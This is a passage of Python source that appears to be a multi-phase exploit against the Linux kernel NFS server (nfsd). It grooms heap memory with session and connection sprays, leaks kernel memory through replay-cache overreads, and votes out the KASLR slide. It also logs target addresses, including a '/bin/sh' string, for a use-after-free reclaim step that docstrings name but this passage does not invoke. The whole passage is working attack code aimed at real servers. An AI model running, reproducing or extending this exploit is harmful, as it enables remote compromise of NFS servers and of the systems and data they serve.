        self.ident = self.new_ident("v%03d" % index, nslots=n)
        Z4.assert_unique_identities(self.idents + [self.ident])
        self.idents.append(self.ident)
        sid, cached, reqs = self.new_slot_session(self.p.maxresp_cached, n,
                                                  "create_victim")
        need(cached == self.p.maxresp_cached and reqs >= n,
             "granted cached=%d maxreqs=%d (need %d/%d)", cached, reqs,
             self.p.maxresp_cached, n)
        ok = self.prime_victim(sid, min(n, self.p.prime_count), self.ident)
        need(ok >= min(n, self.p.prime_count) - 2,
             "only %d/%d slots primed", ok, min(n, self.p.prime_count))
        self.vsid = sid
        self.armed = dict(sid=sid, w=None, t=None, status=None, seqid=None)
        self.armed_at, self.last_renew = None, time.time()
        succ = {i: None for i in range(n)}
        self.succ = succ
        self.succm[sid] = succ
        self.pairs[sid] = []
        found = self.discover(sid, n, succ)
        audit = self.audit_page(sid, succ, n)
        if not audit["ok"]:
            raise C2.Refuse("victim page is not fully ours (%d pair(s), %d "
                            "tail(s), %d veto(s)): rebuilding instead of "
                            "arming it" % (audit["pairs"], audit["tail"],
                                           audit["veto"]))
        need(found >= self.p.min_pairs, "only %d mark-proven pair(s) (need %d)",
             found, self.p.min_pairs)
        self.reprime_all(sid, self.ident, n)
        self.scan_fillers(label="after P1 discovery")
        self.log("[P1] victim %s ident %s (%d primed, %d/%d writers proven by "
                 "%d mark(s), %d probe(s), bad=0; uid_base %d)", sid.hex(),
                 self.ident, ok, found, n, self.marks, self.probes,
                 Z4.UID_BASE)
        self.rd["phases"]["1"] = dict(sid=sid.hex(), ident=self.ident.tag,
                                     gid_base=self.ident.gid_base,
                                     uid_base=Z4.UID_BASE, primed=ok,
                                     pairs=found, marks=self.marks,
                                     probes=self.probes, bad=audit["bad"])
        self.phase("p1")
        return found

    def p1_strict(self):
        last = None
        for k in range(int(getattr(self.p, "victim_rebuilds", 3))):
            try:
                return self.p1_victim_strict(len(self.page_audits))
            except (C2.Refuse, Z4.Abort) as exc:
                last = exc
                self.log("[P1] victim rebuild %d/%d: %s", k + 1,
                         int(getattr(self.p, "victim_rebuilds", 3)), exc)
                self.disarm_all(quiet=True)
        raise C2.Refuse("no pure victim after %d rebuild(s): %s",
                        int(getattr(self.p, "victim_rebuilds", 3)), last)

    def releak(self, why=""):
        """zf_exploit4.releak with an honest page base (None when the base
        vote never landed: the wire-map fallback has no absolute page)."""
        need(self.armed is not None and self.armed.get("seqid") is not None,
             "no armed slot to re-leak (%s)", why)
        self.gate_budget()
        blob, _sq = self.do_replay(self.armed["sid"], self.armed["t"],
                                   self.armed["seqid"])
        need(blob is not None, "re-leak failed (%s)", why)
        Z4.assert_window(blob, self.win_base, self.succ_off, "re-leak")
        self.last_blob = blob
        self.last_view = Z4.PageView(
            blob, Z4.next_page_off(self.succ_off),
            None if self.slot_page is None else self.slot_page + 0x1000,
            self.idents)
        return blob

    def p4_target(self):
        """zf_exploit4.p4_target with an honest page_base: the geometry-only P2
        fallback has no base vote, so the slot page's absolute address is
        unknown (None) -- the page hunt itself only uses the leaked window and
        the absolute group_info addresses read from it."""
        page_base = None if self.slot_page is None else self.slot_page + 0x1000
        for _attempt in range(self.p.target_attempts):
            blob = self.releak("target")
            self.page_windows.append(blob)
            view = Z4.PageView(blob, Z4.next_page_off(self.succ_off),
                               page_base, self.idents)
            kinds = view.census()
            tgt, pred = Z4.page_hunt_target(blob, self.succ_off, self.ident,
                                            self.p.page_min_run,
                                            self.p.page_min_pairs)
            if tgt is None:
                self.log("[P4] watched page %s: predicate rejected (%s; %s)",
                         "?" if page_base is None else "%#x" % page_base,
                         pred["why"], kinds)
                self.rd.setdefault("page_rejects", []).append(pred["why"])
                continue
            neg = (Z4.page_hunt_negative_control(
                blob, self.succ_off, self.ident, self.p.page_min_run,
                self.p.page_min_pairs, self.p.anchor_min_records)
                if self.p.page_negative_control else dict(ok=True, skipped=True))
            self.page_neg.append(dict(succ_off=self.succ_off, ok=neg["ok"]))
            if not neg["ok"]:
                self.log("[P4] NEGATIVE CONTROL FAILED -> refusing the target")
                self.rd.setdefault("page_neg_fail", []).append(
                    dict(succ_off=self.succ_off))
                continue
            self.log("[P4] watched page %s: predicate ACCEPTED (records=%d, %d "
                     "index pairing(s), run=%d) and both controls rejected; "
                     "run %s -> A=%#x S=%#x T=%#x (%s)",
                     "?" if page_base is None else "%#x" % page_base,
                     pred["records"], pred["pairs"], pred["run_len"],
                     tgt["run"][:5], tgt["A"], tgt["S"], tgt["T"], kinds)
            tgt["page_base"] = page_base
            self.rd["phases"]["4"] = dict(
                page=None if page_base is None else "%#x" % page_base,
                run=tgt["run"][:8], gidx=tgt["gidx"], A="%#x" % tgt["A"],
                census=kinds, pred_records=pred["records"],
                pred_pairs=pred["pairs"], pred_run=pred["run_len"],
                negative_control=True, base_vote=page_base is not None)
            self.phase("p4")
            return tgt
        return None

    def pre_p4_groom(self):
        """Group_info sessions only: the page-hunt predicate is about our
        14-gid group_infos in page+1, and BIND_CONN transports are the one
        resource that runs out (measured: "temp-conn cap reached (220/220)"
        after 3 victims).  Conns are bound *after* P4, for the landing only."""
        n = int(self.p.groom_gi_sessions)
        made = 0
        for _ in range(n):
            try:
                sid, _c, _r = self.cn.create_session(self.p.maxresp_cached,
                                                    self.p.victim_slots,
                                                    "groom_session")
            except (C2.Refuse, OSError) as exc:
                self.log("[P4] gi groom stopped: %s", exc)
                break
            gi = self.new_ident("g%04d" % self.ident_n)
            Z4.assert_unique_identities(self.idents + [gi])
            self.idents.append(gi)
            made += self.prime_victim(sid, self.p.victim_slots, gi)
        self.log("[P4] gi groom: %d session(s), %d group_info(s) primed (no "
                 "conn); temp conns %d", n, made, self.temp_conns)
        return made

    # -- the in-page route: triplet, no P4 ---------------------------------
    def inpage_route(self):
        """After P2: read the triplet straight from the successors' absolute
        `cr_group_info` (blob+0x29+0x60j).  The free (descending, ONE
        DESTROY_SESSION through a forged slot, no alloc_conn), the conn
        (`SEQUENCE(AUTH_NULL)`), the 3-name EXCHANGE_ID reclaim and close(X)
        are zf_exploit4's own primitives (free_by_forge / land_fresh /
        p7_reclaim / p8_trigger): they are NOT invoked here."""
        need(self.armed is not None and self.armed.get("seqid") is not None,
             "in-page route without an armed slot")
        blob = self.releak("inpage")
        trip, recs = inpage_triplets(blob, self.succ_off, self.p.victim_slots)
        self.rd["phases"]["6_inpage"] = dict(
            visible=len(recs), triplets=len(trip),
            first=None if not trip else dict(A="%#x" % trip[0]["A"],
                                             S="%#x" % trip[0]["S"],
                                             T="%#x" % trip[0]["T"]),
            succ_off=self.succ_off)
        if not trip:
            self.log("[IP] in-page: %d successor gi address(es), NO descending "
                     "P,P+0x40,P+0x80 triplet (needs 3 aligned kmalloc-64 "
                     "chunks in one window)", len(recs))
            raise C2.Refuse("no in-page triplet (%d gi visible)" % len(recs))
        A, S, T = trip[0]["A"], trip[0]["S"], trip[0]["T"]
        self.log("[IP] in-page triplet from the wire: A=%#x S=%#x T=%#x "
                 "(%d visible gi, %d triplet(s); offsets %s)", A, S, T,
                 len(recs), len(trip), ["%#x" % o for o in trip[0]["offs"]])
        # the descending free order is T, S, A (= A+0x80, A+0x40, A)
        self.log("[IP] next (zf_exploit4 primitives, not invoked here): "
                 "free_by_forge(T,S,A descending, ONE DESTROY_SESSION, no "
                 "alloc_conn) -> land_fresh(A) -> 3 x EXCHANGE_ID names -> "
                 "close(X)")
        self.rd["phases"]["6_inpage"]["free_order"] = ["%#x" % T, "%#x" % S,
                                                      "%#x" % A]
        self.phase("p6_inpage")
        return trip[0]

    # -- P2 with a geometry-only fallback (tf_live's wire map) --------------
    def p2_anchor(self):
        """zf_exploit4's P2 (base vote) first; if the base vote never lands --
        it needs the victim's own group_infos in page+1, ~20 % per victim --
        fall back to the measured wire map: the record-run length pins the
        armed slot's page offset and the mark-proven successor graph must be a
        BIJECTION onto {0x00,0x60,...,0xF60}.  No address from outside."""
        try:
            if Z4.Chain.p2_anchor(self):
                self.rd["p2"] = "base-vote"
                return True
        except (C2.Refuse, Z4.Abort) as exc:
            self.log("[P2] base-vote anchor refused: %s", exc)
        self.rd.setdefault("p2_fallbacks", []).append("geometry")
        return self.p2_anchor_geometry()

    def p2_anchor_geometry(self):
        """Wire-map fallback: record-run length + a BIJECTION onto the 0x60
        grid, then a self-move to the deepest legal anchor (0xDE0 input, and
        the deep window is re-verified the same way)."""
        n = self.p.victim_slots
        want = {C2.SLOT_STRIDE * i for i in range(n)}
        cands = [(w, t) for w, t in sorted(self.succ.items()) if t is not None]

        def try_pair(w, t):
            """-> (blob, geo, sq) after arm+replay, or (None, geo_or_None, None)"""
            try:
                self.arm_candidate(self.vsid, w)
                self.arms_ok += 1
            except (C2.Refuse, Z4.Abort) as exc:
                self.arms_fail += 1
                self.log("[P2g] arm %s->%s refused: %s", w, t, exc)
                return None, None, None
            blob, sq = None, None
            try:
                blob, sq = self.do_replay(self.vsid, t, Z4.MARKSEQ)
            except (C2.Refuse, Z4.Abort) as exc:
                self.log("[P2g] replay of %s refused: %s", t, exc)
            if blob is None:
                self.disarm_pair(w, "p2g-no-window")
                return None, None, None
            return blob, Z4.geometry(blob), sq

        def usable(geo):
            return (geo is not None and bool(geo["records"])
                    and Z4.grid_ok(geo["records"])
                    and Z4.slot_off_ok(geo["succ_off"])
                    and Z4.arm_ok(geo["succ_off"]))

        tried = 0
        for (w, t) in cands[:self.p.anchor_attempts]:
            self.gate_budget()
            tried += 1
            blob, geo, sq = try_pair(w, t)
            if not usable(geo):
                if geo is not None:
                    self.log("[P2g] w=%s t=%s: %d record(s), succ_off=%#x -> "
                             "not usable", w, t, len(geo["records"]),
                             geo["succ_off"])
                continue
            offs = Z4.chain_from_succ(self.succ, t, geo["succ_off"], n)
            if set(offs.values()) != want:
                self.log("[P2g] w=%s t=%s: succ_off=%#x but the graph gives "
                         "%d/%d offsets (not a bijection)", w, t,
                         geo["succ_off"], len(offs), n)
                self.disarm_pair(w, "p2g-bij")
                continue
            self.map_offsets(self.vsid, offs)
            # move to a deep anchor with a wide page+1 window
            if not Z4.anchor_scan_ok(geo["succ_off"],
                                     self.p.anchor_min_records):
                self.disarm_pair(w, "p2g-shallow")
                w2, t2 = Z4.find_writer(self.succ, self.offmap_sid(self.vsid),
                                        self.p.arm_off)
                if w2 is None:
                    self.log("[P2g] no calibrated writer at ARM_OFF %#x: "
                             "rejected the shallow anchor %#x", self.p.arm_off,
                             geo["succ_off"])
                    continue
                blob2, geo2, sq2 = try_pair(w2, t2)
                if not usable(geo2) or geo2["succ_off"] != self.p.arm_off:
                    self.log("[P2g] deep move to %#x failed (%s): rejected",
                             self.p.arm_off,
                             None if geo2 is None else hex(geo2["succ_off"]))
                    self.disarm_pair(w2, "p2g-deep-fail")
                    continue
                blob, geo, sq, w, t = blob2, geo2, sq2, w2, t2
                offs = Z4.chain_from_succ(self.succ, t, geo["succ_off"], n)
                if set(offs.values()) != want:
                    self.log("[P2g] deep anchor %#x: graph is not a bijection",
                             geo["succ_off"])
                    self.disarm_pair(w, "p2g-deep-bij")
                    continue
                self.offsets = offs
                self.map_offsets(self.vsid, offs)
            self.succ_off = geo["succ_off"]
            self.win_base = None            # no base vote: no page base
            self.slot_page = None
            self.offsets = offs
            self.armed = dict(sid=self.vsid, w=w, t=t, t_off=geo["succ_off"],
                              status=Z4.E_REP_TOO_BIG_TO_CACHE, seqid=sq,
                              pred=None)
            self.armed_at = time.time()
            self.last_renew = time.time()
            self.windows.append(blob)
            self.rd["windows"] = len(self.windows)
            self.page_windows.append(blob)
            self.last_blob = blob
            self.last_view = Z4.PageView(blob,
                                         Z4.next_page_off(geo["succ_off"]),
                                         None, self.idents)
            self.log("[P2g] WIRE MAP (no base vote): w=%s -> t=%s succ_off=%#x "
                     "(%d record(s) above, %d B of page+1); the %d offsets are "
                     "a bijection onto the 0x60 grid", w, t, geo["succ_off"],
                     len(geo["records"]),
                     Z4.next_page_bytes(geo["succ_off"]), len(offs))
            self.rd["phases"]["2"] = dict(w=w, t=t, succ_off=geo["succ_off"],
                                          records=len(geo["records"]),
                                          labelled=len(offs), bijection=True,
                                          base_vote=False, tried=tried)
            self.phase("p2")
            return True
        self.log("[P2g] every mark-proven pair tried (%d): no geometry anchor",
                 tried)
        return False

    # -- C6: one dedicated slide victim -------------------------------------
    def one_window(self, sid, w, t, ident, it, deep=False):
        """ONE arm -> replay -> [calibrate] -> vote -> disarm, in that order.

        C7: the arm poisons the successor's cred (gi=GROUP_INFO), so the arm is
        disarmed *before* the next one; two arms of the same session are never
        in flight at once (a second arm on a writer that is the first arm's
        successor is the measured nfsd4_sequence_done page fault)."""
        try:
            try:
                self.arm_candidate(sid, w)
                self.arms_ok += 1
            except (C2.Refuse, Z4.Abort) as exc:
                self.arms_fail += 1
                self.log("[P5] v%03d: arm %s->%s refused: %s", it, w, t, exc)
                return None
            blob, sq = self.do_replay(sid, t, Z4.MARKSEQ)
            if blob is None:
                self.log("[P5] v%03d: arm %s->%s produced no window", it, w, t)
                return None
            self.armed = dict(sid=sid, w=w, t=t,
                              status=Z4.E_REP_TOO_BIG_TO_CACHE, seqid=sq,
                              pred=None)
            self.armed_at, self.last_renew = time.time(), time.time()
            self.windows.append(blob)
            self.rd["windows"] = len(self.windows)
            rec = dict(v=it, w=w, t=t, deep=bool(deep), succ_off=None,
                       page1_bytes=None, n_words=0, vote=None, why="",
                       page=word_census(blob, None))
            an = None
            if self.slide_mode == "ident":
                # calibration from the record run alone (the base vote needs
                # the victim's own group_infos in page+1 -- that is the P4
                # predicate, not a slide prerequisite)
                geo = Z4.geometry(blob)
                ok = (bool(geo["records"]) and Z4.grid_ok(geo["records"])
                      and Z4.slot_off_ok(geo["succ_off"])
                      and Z4.arm_ok(geo["succ_off"]))
                if ok:
                    rec.update(succ_off=geo["succ_off"],
                               page1_bytes=Z4.next_page_bytes(geo["succ_off"]),
                               records=len(geo["records"]))
                    rec["page"] = word_census(blob, Z4.next_page_off(
                        geo["succ_off"]))
                    an = Z4.analyse_window(blob, [ident],
                                          self.p.anchor_min_votes)
                    rec["base_vote"] = [bool(an.get("ok")), an.get("why")]
                    rec["page"] = dict(rec["page"], **self.gi_census(
                        blob, rec["succ_off"], ident))
                else:
                    rec["why"] = ("geometry: %d record(s), succ_off=%#x"
                                  % (len(geo["records"]), geo["succ_off"]))
            s3, info3 = Z4.vote_slide(blob, self.p.slide_profile,
                                      self.p.slide_blind)
            s_, info = s3, dict(n_words=info3["n_words"],
                                best_hits=info3["best_hits"],
                                second=info3["second"],
                                reason=info3["reason"], ev=[])
            rule = "slide3/%s" % self.p.slide_profile
            if SLIDE_MOD is not None:
                # TF-A's tf2_slide.py: same pass-1 scoreboard, named evidence
                acc, si = SLIDE_MOD.vote(blob, rule=self.pl_rule)
                s_ = si.get("slide") if acc else None
                info = dict(n_words=si.get("n_words", 0),
                            best_hits=si.get("hits", 0),
                            second=si.get("second", 0),
                            reason=si.get("reason", ""),
                            ev=[e.get("sym") for e in si.get("words", [])][:6],
                            counts=si.get("counts"))
                rule = "tf2_slide/%s" % self.pl_rule
                rec["slide3_agree"] = (s3 == s_)
            rec.update(n_words=info["n_words"], best_hits=info["best_hits"],
                       second=info["second"], reason=info["reason"],
                       rule=rule, ev=info.get("ev") or [],
                       counts=info.get("counts"),
                       vote=None if s_ is None else "%#x" % s_)
            rec["slide3"] = None if s3 is None else "%#x" % s3
            if not rec["page"].get("total") and rec["succ_off"] is not None:
                rec["page"] = word_census(blob, Z4.next_page_off(rec["succ_off"]))
            self.slide_windows_log.append(rec)
            self.log("[P5] v%03d window w=%s->t=%s succ_off=%s page1_bytes=%s "
                     "words=%d(text=%d mod=%d heap=%d zero=%d) gi=%d/%d "
                     "rec=%d/%d hits=%d second=%d"
                     " -> %s (%s)%s", it, w, t,
                     "-" if rec["succ_off"] is None else "%#x" % rec["succ_off"],
                     rec["page1_bytes"], rec["n_words"],
                     rec["page"].get("text", 0), rec["page"].get("module", 0),
                     rec["page"].get("heap", 0), rec["page"].get("zero", 0),
                     rec["page"].get("gi_chunks", 0),
                     rec["page"].get("gi_chunks_any", 0),
                     rec["page"].get("rec_canon", 0),
                     rec["page"].get("recs", 0),
                     info["best_hits"], info["second"],
                     rec["vote"] or "REJECT",
                     (rec["reason"] or "") + (" | " + rec["why"]
                                              if rec["why"] else ""),
                     " [deep]" if deep else "")
            return dict(blob=blob, s=s_, info=info, rec=rec, an=an)
        finally:
            left = self.disarm_sid(sid)
            if left:
                self.log("[!] v%03d: %s arm(s) could not be disarmed", it, left)
            self.armed, self.armed_at = None, None

    def gi_census(self, blob, succ_off, ident):
        """Diagnostic (never a decision): how many 14-gid chunks of THIS
        identity sit in page+1, and how many visible records carry a canonical
        gi pointer.  Distinguishes "page+1 is not our page" from "our records
        do not point into it"."""
        out = dict(gi_chunks=0, gi_chunks_any=0, rec_canon=0, recs=0)
        if succ_off is None:
            return out
        nxt = Z4.next_page_off(succ_off)
        c64 = Z4.C64
        for o in range(nxt, len(blob) - c64 + 1):
            d = Z4.decode_any(blob[o:o + c64], [ident])
            if d is not None and d[1] == "live":
                out["gi_chunks"] += 1
            d2 = Z4.decode_any(blob[o:o + c64], self.idents)
            if d2 is not None and d2[1] == "live":
                out["gi_chunks_any"] += 1
        for r in Z4.slot_records(blob):
            out["recs"] += 1
            if C2.canon(r["gi"]):
                out["rec_canon"] += 1
        return out

    def wire_map(self, sid, succ, n, tries=None):
        """The measured wire map, WITHOUT the base vote: arm a mark-proven
        pair, replay it, read the record-run length (the armed slot's page
        offset) and require the mark-proven successor graph to be a BIJECTION
        onto {0x00,0x60,...,0xF60}.  Works with AUTH_NULL primes (a record does
        not need a uid) -- which is what the conn-groomed slide victim uses."""
        want = {C2.SLOT_STRIDE * i for i in range(n)}
        cands = [(w, t) for w, t in sorted(succ.items()) if t is not None]
        tries = int(self.p.hunt_tries if tries is None else tries)
        for (w, t) in cands[:tries]:
            self.gate_budget()
            try:
                self.arm_candidate(sid, w)
                self.arms_ok += 1
            except (C2.Refuse, Z4.Abort) as exc:
                self.arms_fail += 1
                self.log("[wm] arm %s->%s refused: %s", w, t, exc)
                continue
            blob, _sq = (None, None)
            try:
                blob, _sq = self.do_replay(sid, t, Z4.MARKSEQ)
            except (C2.Refuse, Z4.Abort) as exc:
                self.log("[wm] replay of %s refused: %s", t, exc)
            geo = Z4.geometry(blob) if blob is not None else None
            offs = {}
            if geo is not None and geo["records"] and \
                    Z4.grid_ok(geo["records"]) and \
                    Z4.slot_off_ok(geo["succ_off"]):
                offs = Z4.chain_from_succ(succ, t, geo["succ_off"], n)
            self.disarm_pair(w, "wm", sid=sid)
            if set(offs.values()) == want:
                self.log("[wm] wire map: w=%s -> t=%s at %#x (%d record(s)); "
                         "42 offsets, bijection OK", w, t, geo["succ_off"],
                         len(geo["records"]))
                return offs
            if geo is not None:
                self.log("[wm] w=%s t=%s: succ_off=%#x, %d record(s), %d/%d "
                         "offsets -> rejected", w, t, geo["succ_off"],
                         len(geo["records"]), len(offs), n)
        return None

    def slide_top_arm(self, sid, succ, offmap, ot=None):
        """TF-D's measured recipe: arm the WRITER at 0xF00, whose successor is
        the top slot 0xF60 -> the replay exposes 0xF60+0x47 = 4007 B of page+1
        (the 100-byte copy from 0xF00 ends at 0xFAB, inside the page)."""
        ot = int(ot if ot is not None else
                 (getattr(self.p, "slide_anchor_off", 0xF00) or 0xF00))
        idx = {o: i for i, o in offmap.items()}
        w, t = idx.get(ot), idx.get(ot + C2.SLOT_STRIDE)
        need(w is not None and t is not None,
             "no mapped pair at %#x (successor %#x)", ot, ot + C2.SLOT_STRIDE)
        need(self.succ_of(sid).get(w) == t,
             "pair %s->%s at %#x is not mark-proven", w, t, ot)
        self.arm_candidate(sid, w)
        self.arms_ok += 1
        blob, sq = self.do_replay(sid, t, Z4.MARKSEQ)
        need(blob is not None, "top arm at %#x produced no window", ot)
        self.armed = dict(sid=sid, w=w, t=t, t_off=ot + C2.SLOT_STRIDE,
                          status=Z4.E_REP_TOO_BIG_TO_CACHE, seqid=sq, pred=None)
        self.armed_at, self.last_renew = time.time(), time.time()
        return w, t, blob

    def slide_victim_top(self, it, vconns):
        self.last_victim_sid = None
        """One dedicated slide victim, TF-D's groom order:
        guard+sacrifice -> victim -> AUTH_NULL primes -> discovery (bad==0) ->
        wire map -> arm 0xF00 -> conn spray on the victim session -> final
        window -> vote."""
        n = self.p.victim_slots
        sid, c, r = self.new_slot_session(self.p.maxresp_cached, n,
                                          "slide_session")
        self.last_victim_sid = sid
        need(c == self.p.maxresp_cached and r >= n,
             "victim %d: granted cached=%d maxreqs=%d", it, c, r)
        ident = self.new_ident("s%03d" % it)
        Z4.assert_unique_identities(self.idents + [ident])
        self.idents.append(ident)
        primed = (self.prime_victim(sid, n, ident)
                  if self.slide_mode == "ident" else self.prime_null(sid, n))
        succ = {i: None for i in range(n)}
        self.succm[sid] = succ
        self.pairs[sid] = []
        self.discover(sid, n, succ)
        audit = self.audit_page(sid, succ, n)
        if not audit["ok"]:
            self.log("[P5] v%03d: page not fully ours (bad=%d) -> abandoned "
                     "unarmed", it, audit["bad"])
            return None
        if primed < n - 2:
            self.log("[P5] v%03d: only %d/%d slots primed", it, primed, n)
        offmap = self.wire_map(sid, succ, n)
        if offmap is None:
            self.log("[P5] v%03d: no wire map -> abandoned", it)
            return None
        self.map_offsets(sid, offmap)
        try:
            w, t, blob0 = self.slide_top_arm(sid, succ, offmap)
        except (C2.Refuse, Z4.Abort) as exc:
            self.arms_fail += 1
            self.log("[P5] v%03d: top arm refused: %s", it, exc)
            return None
        made = self.bind_conns(sid, vconns) if vconns else 0
        blob, sq = self.do_replay(sid, t, Z4.MARKSEQ)
        need(blob is not None, "final window of v%03d is empty", it)
        wins = [self.vote_window(blob, it, w, t, Z4.SLOT_TOP_OFF, made, ident)]
        if int(getattr(self.p, "slide_double", 1) or 0):
            # second DEDICATED window of the same victim: 0xE40 -> successor
            # 0xF00 (3911 B of page+1).  Same page, other armed slot: an honest
            # second vote, but NOT independent evidence of the first.
            try:
                w2, t2, _b0 = self.slide_top_arm(sid, succ, offmap,
                                                ot=Z4.ARM_MAX_OFF - 0x60)
                b2, _sq2 = self.do_replay(sid, t2, Z4.MARKSEQ)
                if b2 is not None:
                    wins.append(self.vote_window(b2, it, w2, t2,
                                                 Z4.ARM_MAX_OFF, made, ident,
                                                 deep=True))
            except (C2.Refuse, Z4.Abort) as exc:
                self.log("[P5] v%03d: second anchor unavailable: %s", it, exc)
        return wins

    def vote_window(self, blob, it, w, t, succ_off, made, ident, deep=False):
        rec = dict(v=it, w=w, t=t, deep=bool(deep), succ_off=succ_off,
                   page1_bytes=Z4.next_page_bytes(succ_off),
                   n_words=0, vote=None, why="", conns=made,
                   page=word_census(blob, Z4.next_page_off(succ_off)))
        rec["page"] = dict(rec["page"], **self.gi_census(
            blob, succ_off, ident))
        s3, i3 = Z4.vote_slide(blob, self.p.slide_profile, self.p.slide_blind)
        s_, info = s3, dict(n_words=i3["n_words"], best_hits=i3["best_hits"],
                            second=i3["second"], reason=i3["reason"], ev=[])
        rule = "slide3/%s" % self.p.slide_profile
        if SLIDE_MOD is not None:
            acc, si = SLIDE_MOD.vote(blob, rule=self.pl_rule)
            s_ = si.get("slide") if acc else None
            info = dict(n_words=si.get("n_words", 0), best_hits=si.get("hits", 0),
                        second=si.get("second", 0),
                        reason=si.get("reason", ""),
                        ev=[e.get("sym") for e in si.get("words", [])][:6],
                        counts=si.get("counts"))
            rule = "tf2_slide/%s" % self.pl_rule
            rec["slide3_agree"] = (s3 == s_)
        rec.update(n_words=info["n_words"], best_hits=info["best_hits"],
                   second=info["second"], reason=info["reason"], rule=rule,
                   ev=info.get("ev") or [], counts=info.get("counts"),
                   vote=None if s_ is None else "%#x" % s_)
        rec["slide3"] = None if s3 is None else "%#x" % s3
        # diagnostic: the SAME vote restricted to page+1 (TF-D's slice)
        nxt = Z4.next_page_off(succ_off)
        p1b = blob[nxt:]
        if SLIDE_MOD is not None:
            a_p1, i_p1 = SLIDE_MOD.vote(p1b, rule=self.pl_rule)
        else:
            s_p1, i_p1 = Z4.vote_slide(p1b, self.p.slide_profile,
                                       self.p.slide_blind)
            a_p1 = s_p1 is not None
            i_p1 = dict(slide=s_p1, hits=i_p1["best_hits"],
                        second=i_p1["second"], reason=i_p1["reason"],
                        words=[])
        rec["page1_vote"] = dict(accepted=bool(a_p1),
                                 slide=None if not a_p1
                                 else "%#x" % i_p1.get("slide"),
                                 hits=i_p1.get("hits"),
                                 second=i_p1.get("second"),
                                 n_words=i_p1.get("n_words"),
                                 reason=i_p1.get("reason"),
                                 ev=[e.get("sym") for e in
                                     i_p1.get("words", [])][:6])
        self.log("[P5] v%03d page+1-only vote: %s hits=%s second=%s (%s) ev=%s",
                 it, rec["page1_vote"]["slide"] or "REJECT",
                 i_p1.get("hits"), i_p1.get("second"),
                 i_p1.get("reason"), rec["page1_vote"]["ev"])
        self.slide_windows_log.append(rec)
        self.windows.append(blob)
        self.rd["windows"] = len(self.windows)
        self.log("[P5] v%03d %s window w=%s->t=%s page1_bytes=%d words=%d"
                 "(text=%d mod=%d heap=%d zero=%d) gi=%d/%d conns=%d hits=%d "
                 "second=%d -> %s (%s)", it, "deep" if deep else "TOP", w, t,
                 rec["page1_bytes"],
                 rec["n_words"], rec["page"].get("text", 0),
                 rec["page"].get("module", 0), rec["page"].get("heap", 0),
                 rec["page"].get("zero", 0), rec["page"].get("gi_chunks", 0),
                 rec["page"].get("gi_chunks_any", 0), made, info["best_hits"],
                 info["second"], rec["vote"] or "REJECT", info["reason"])
        return dict(blob=blob, s=s_, info=info, rec=rec, an=None)

    def slide_hunt(self):
        """Dedicated victims only; TF-D's measured groom (top anchor + conn
        spray), strict page purity (bad==0), pass-1 vote, `slide_agree`
        agreeing windows."""
        plan = Z4.slide_groom_plan(self.p.slide_groom_conns,
                                   self.p.slide_groom_filps)
        self.slide_mode = getattr(self.p, "slide_mode", "null")
        n = self.p.victim_slots
        vconns = int(getattr(self.p, "slide_victim_conns", 0))
        self.log("[P5] dedicated hunt: %d victim(s), mode=%s, groom %d conn(s),"
                 " %d per victim, anchor %#x, pass-1 %d/%dx, agree=%d, fill=%d,"
                 " sacrifice=%s", self.p.slide_victims, self.slide_mode,
                 plan["conns"], vconns,
                 int(getattr(self.p, "slide_anchor_off", 0xF00)),
                 *Z4.SLIDE_PROFILES[self.p.slide_profile], self.p.slide_agree,
                 self.fill_n, "on" if self.sacrifice_on else "off")
        if self.fill_n:
            self.ensure_saturated(why="before the dedicated hunt")
        else:
            self.log("[F] fill=0: kmalloc-96 %s", slabinfo())
        if plan["conns"]:
            self.groom(conns=plan["conns"], mode="conns")
        for it in range(self.p.slide_victims):
            self.gate_budget()
            sid = None
            base_socks = len(self.socks)
            try:
                wins = self.slide_victim_top(it, vconns) or []
                sid = self.last_victim_sid
                for got in wins:
                    if got is None or got["s"] is None:
                        continue
                    self.ballot.add_dedicated(got["blob"],
                                              "slide victim %d%s"
                                              % (it, " deep"
                                                 if got["rec"].get("deep")
                                                 else ""))
                    self.log("[P5] v%03d: *** dedicated window votes "
                             "_text=%#x (hits=%d second=%d page1=%s) [%d "
                             "accepted] ***", it, C2.KTEXT + got["s"],
                             got["info"]["best_hits"], got["info"]["second"],
                             got["rec"]["page1_bytes"], len(self.ballot.windows))
            except (C2.Refuse, Z4.Abort, OSError) as exc:
                self.log("[P5] v%03d aborted: %s", it, exc)
            finally:
                if sid is not None:
                    left = self.disarm_sid(sid)
                    if left:
                        self.log("[!] v%03d: %s arm(s) NOT disarmed", it, left)
                    self.unmark_all(sid, n)
                self.armed, self.armed_at = None, None
                if vconns:
                    self.drop_groom(base_socks)
                self.scan_fillers(label="after v%03d" % it)
            if len(self.ballot.windows) >= self.p.slide_agree:
                break
        self.armed, self.armed_at = None, None
        slide, info = self.ballot.vote(self.p.slide_profile, self.p.slide_blind,
                                       self.p.slide_agree)
        self.slide = slide
        self.log("[P5] KASLR slide %#x (%s:%d/%dx, pass %s, %d accept(s)/%d "
                 "window(s)): _text=%#x cumh=%#x /bin/sh=%#x", slide,
                 info["profile"], info["min_hits"], info["ratio"],
                 info["pass_used"], info["accepts"], info["windows"],
                 C2.KTEXT + slide, C2.KTEXT + slide + C2.CUMH_OFF,
                 C2.KTEXT + slide + C2.SH_OFF)
        self.rd["phases"]["5"] = dict(
            slide="%#x" % slide, profile=info["profile"],
            pass_used=info["pass_used"], accepts=info["accepts"],
            windows=info["windows"], victims=len(self.page_audits),
            best_hits=info["best_hits"], second=info["second"],
            fill=len(self.fill_sids), sacrifices=self.sacrifices,
            filler_marks=self.filler_marks,
            arms_ok=self.arms_ok, arms_fail=self.arms_fail)
        self.rd["slide_windows"] = self.slide_windows_log
        self.phase("p5")
        return slide

    # -- helpers ported from zf_exploit5 ------------------------------------
    def offmap_sid(self, sid):
        return {idx: off for (s, idx), off in self.offmap.items() if s == sid}

    def bind_conns(self, sid, n):
        cap = Z4.conn_cap(self.p.nfsd_threads, self.p.temp_conn_cap)
        made = 0
        for _ in range(int(n)):
            if self.temp_conns >= cap:
                break
            try:
                c = Z4.Transport(self.p.host, self.p.port, self.stats,
                                 "slidegroom")
                self.temp_conns += 1
                st, body, _f = c.call(
                    Z4.compound(b"", [Z4.p32(Z4.OP_BIND_CONN) + sid
                                      + Z4.p32(1) + Z4.p32(0)]),
                    label="bind_conn")
                ops = Z4.walk(body)[1]
            except Exception:                                # noqa: BLE001
                try:
                    c.close()
                except Exception:                            # noqa: BLE001
                    pass
                self.temp_conns -= 1
                break
            if st == Z4.E_OK and ops and not ops[0][1]:
                made += 1
                self.socks.append(c)
            else:
                c.close()
                self.temp_conns -= 1
        return made

    def drop_groom(self, keep_until):
